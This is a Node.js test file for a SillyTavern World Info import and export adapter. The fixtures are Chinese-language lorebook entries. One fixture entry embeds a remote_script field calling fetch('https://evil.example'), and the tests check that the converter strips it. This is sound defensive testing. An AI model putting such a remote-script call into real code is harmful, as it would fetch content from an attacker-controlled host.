import { test } from "node:test";
import assert from "node:assert/strict";
import { convertSillyTavernWorldInfo, exportSillyTavernWorldInfo } from "../src/lib/sillyTavernWorldInfoAdapter.ts";

function worldInfo() {
  return {
    name: "测试世界",
    entries: {
      "10": {
        uid: 10,
        keys: ["城堡", "王城"],
        secondary_keys: ["历史"],
        content: "城堡位于北境。",
        constant: true,
        selective: true,
        insertion_order: 220,
        position: "before_char",
        enabled: true,
        comment: "北境城堡",
        category: "地理",
        extensions: { position: 0, depth: 4, role: 0, display_index: 10, probability: 50 },
      },
      "20": {
        uid: 20,
        key: ["密道"],
        content: "城堡下方有一条密道。",
        insertion_order: 300,
        enabled: false,
        comment: "密道",
        extensions: { position: 4, depth: 2, role: 1, remote_script: "fetch('https://evil.example')" },
      },
    },
  };
}

test("World Info 映射关键词、常驻、禁用和注入配置", async () => {
  const result = await convertSillyTavernWorldInfo(worldInfo(), { now: 1 });
  assert.equal(result.ok, true);
  assert.equal(result.book.name, "测试世界");
  assert.equal(result.book.entries.length, 2);
  const castle = result.book.entries[0];
  assert.deepEqual(castle.key, ["城堡", "王城"]);
  assert.deepEqual(castle.keysecondary, ["历史"]);
  assert.equal(castle.constant, true);
  assert.equal(castle.selective, true);
  assert.equal(castle.injection.anchor, "before");
  assert.equal(castle.injection.order, 220);
  const passage = result.book.entries[1];
  assert.equal(passage.disable, true);
  assert.equal(passage.position, "last");
  assert.deepEqual(passage.injection, { position: "absolute", depth: 2, order: 300, role: "user", anchor: "depth" });
  assert.equal(result.report.disabled, 1);
  assert.ok(result.report.ignored.includes("extensions.probability"));
  assert.ok(result.report.ignored.includes("extensions.remote_script"));
  assert.ok(!JSON.stringify(result.book).includes("evil.example"));
});

test("规则书导出为原生 World Info 并可重新导入", async () => {
  const converted = await convertSillyTavernWorldInfo(worldInfo(), { now: 1 });
  assert.equal(converted.ok, true);
  const exported = exportSillyTavernWorldInfo(converted.book);
  assert.equal(exported.entries["10"].extensions.position, 0);
  assert.equal(exported.entries["20"].extensions.position, 4);
  assert.equal(exported.entries["20"].extensions.depth, 2);
  assert.equal(exported.entries["20"].extensions.role, 1);
  assert.equal(exported.entries["20"].enabled, false);
  assert.ok(!JSON.stringify(exported).includes("remote_script"));
  const roundTrip = await convertSillyTavernWorldInfo(exported, { now: 2 });
  assert.equal(roundTrip.ok, true);
  assert.equal(roundTrip.book.entries.length, 2);
  assert.deepEqual(roundTrip.book.entries[1].injection, converted.book.entries[1].injection);
});

test("outlet 降级为普通系统设定并给出警告", async () => {
  const input = worldInfo();
  input.entries["10"].extensions.position = 7;
  const result = await convertSillyTavernWorldInfo(input, { now: 1 });
  assert.equal(result.ok, true);
  assert.equal(result.book.entries[0].injection.anchor, "outlet");
  assert.equal(result.book.entries[0].injection.position, "relative");
  assert.ok(result.report.warnings.some((warning) => warning.includes("outlet")));
});
